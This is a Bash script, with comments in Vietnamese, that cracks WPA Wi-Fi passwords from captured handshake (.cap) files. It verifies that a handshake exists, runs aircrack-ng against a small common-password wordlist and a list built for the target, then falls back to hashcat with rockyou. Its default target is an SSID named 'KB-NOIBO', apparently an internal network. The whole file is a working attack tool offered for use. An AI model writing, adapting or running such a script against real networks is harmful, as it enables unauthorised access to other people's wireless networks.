#!/usr/bin/env bash
# Crack file .cap (không cần root)
# Usage: ./crack-cap.sh [SSID]           # wordlist nhỏ → tự thử rockyou nếu fail
#        ./crack-cap.sh [SSID] --rockyou # chỉ hashcat + rockyou
#        ./crack-cap.sh /path/file.cap
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=lib/target.sh
source "$ROOT/lib/target.sh"

ARG="${1:-KB-NOIBO}"
MODE="${2:-}"

if [[ "$ARG" == "--rockyou" ]]; then
  exec "$ROOT/crack-rockyou.sh" "${2:-KB-NOIBO}"
fi

if [[ "$MODE" == "--rockyou" ]]; then
  exec "$ROOT/crack-rockyou.sh" "$ARG"
fi

if [[ -f "$ARG" ]]; then
  CAP="$ARG"
  SSID=""
else
  SSID="$ARG"
  target_set_paths "$SSID"
  CAP=$(target_latest_cap)
fi

if [[ ! -f "$CAP" ]]; then
  echo "Không thấy file .cap cho '$ARG'."
  ls -1 "$ROOT/captures/"*.cap 2>/dev/null || true
  exit 1
fi

echo "[*] Dùng cap: $CAP"

if ! target_has_handshake "$CAP"; then
  echo "[-] Chưa có WPA handshake trong $CAP"
  aircrack-ng "$CAP" 2>&1 || true
  exit 1
fi

if [[ -n "$SSID" ]]; then
  target_build_wordlist
else
  COMBINED="/tmp/wifi-crack-combined.txt"
  cat "$ROOT/wordlists/10k-most-common.txt" > "$COMBINED" 2>/dev/null || true
fi

BSSID_FLAG=()
if [[ -n "${SSID:-}" ]]; then
  target_resolve "$SSID" wlan0 2>/dev/null && BSSID_FLAG=(-b "$BSSID")
fi

echo "[*] [1/2] aircrack-ng (wordlist nhỏ) ..."
LOG="/tmp/wifi-crack-$$.log"
if aircrack-ng -w "$COMBINED" "${BSSID_FLAG[@]}" "$CAP" 2>&1 | tee "$LOG"; then
  if grep -q 'KEY FOUND' "$LOG"; then
    PASS=$(grep 'KEY FOUND' "$LOG" | tail -1 | sed 's/.*\[\(.*\)\].*/\1/')
    echo "[+] Pass: $PASS"
    exit 0
  fi
fi

echo ""
echo "[*] [2/2] Wordlist nhỏ không ra → thử rockyou (hashcat) ..."
exec "$ROOT/crack-rockyou.sh" "$CAP"
